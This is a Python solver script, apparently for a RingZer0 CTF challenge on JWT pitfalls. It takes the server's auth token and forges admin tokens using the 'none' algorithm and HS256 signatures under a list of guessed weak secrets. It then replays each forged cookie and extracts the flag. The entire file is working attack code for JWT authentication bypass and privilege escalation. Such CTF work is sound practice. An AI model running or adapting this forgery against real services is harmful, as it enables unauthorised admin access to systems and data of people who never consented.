#!/usr/bin/env python3
import base64
import hashlib
import hmac
import json
import re
import urllib.error
import urllib.request

URL = "http://challenges.ringzer0ctf.com:10307/index.php"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}:;,.@!?#$%^&*+=/\\|~`'\"()\[\]<>\-]+")


def b64u(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def b64ud(seg):
    seg += "=" * ((4 - len(seg) % 4) % 4)
    return base64.urlsafe_b64decode(seg)


def jwt(header, payload, secret=None, blank_sig=False):
    head = b64u(json.dumps(header, separators=(",", ":")).encode())
    pay = b64u(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{head}.{pay}".encode()
    if secret is None:
        sig = "" if blank_sig else b64u(b"")
    else:
        sig = b64u(hmac.new(secret.encode(), signing_input, hashlib.sha256).digest())
    return f"{head}.{pay}.{sig}"


def get_initial():
    opener = urllib.request.build_opener(urllib.request.HTTPRedirectHandler())
    try:
        resp = opener.open(URL, timeout=10)
        body = resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        resp = exc
        body = exc.read().decode("utf-8", "replace")
    cookies = resp.headers.get_all("Set-Cookie") or []
    auth = None
    for c in cookies:
        if c.startswith("auth="):
            auth = c.split(";", 1)[0].split("=", 1)[1]
    return auth, body


def fetch_with(token):
    req = urllib.request.Request(URL, headers={"Cookie": "auth=" + token})
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except Exception as exc:
        return "ERR", repr(exc)


def main():
    issued, baseline_body = get_initial()
    print("ISSUED", issued, flush=True)
    h, p, s = issued.split(".")
    header = json.loads(b64ud(h))
    payload = json.loads(b64ud(p))
    print("HEADER", header, flush=True)
    print("PAYLOAD", payload, flush=True)
    status, body = fetch_with(issued)
    print("BASE_WITH_COOKIE", status, repr(body), flush=True)

    mutated_payloads = []
    for admin_name in ("admin", "administrator", "root", "Mr.Un1k0d3r"):
        q = dict(payload)
        q["username"] = admin_name
        mutated_payloads.append(q)
    q = dict(payload)
    q["username"] = "admin"
    q["admin"] = True
    mutated_payloads.append(q)

    secrets = [
        "", "secret", "key", "password", "admin", "guest", "ringzer0", "ringzer0ctf",
        "jwt", "jwtpitfall", "jwt-pitfall-1", "Mr.Un1k0d3r", "un1k0d3r",
        "challenge", "chal", "1", "FLAG", "flag",
    ]

    tests = []
    for mp in mutated_payloads:
        for alg in ("none", "None", "NONE"):
            tests.append((f"none {alg} {mp}", jwt({"typ": "JWT", "alg": alg}, mp, None, True)))
        for secret in secrets:
            tests.append((f"hs256 secret={secret!r} {mp}", jwt({"typ": "JWT", "alg": "HS256"}, mp, secret)))

    seen = set()
    for label, tok in tests:
        status, body = fetch_with(tok)
        flag = FLAG_RE.search(body)
        changed = (status, body) != (500, "") and body != "You are not admin"
        if changed or flag:
            key = (status, body)
            if key not in seen:
                seen.add(key)
                print("HIT", label, "status", status, flush=True)
                print("TOKEN", tok, flush=True)
                print("BODY", repr(body[:1200]), flush=True)
        if flag:
            print("FLAG", flag.group(0), flush=True)


if __name__ == "__main__":
    main()
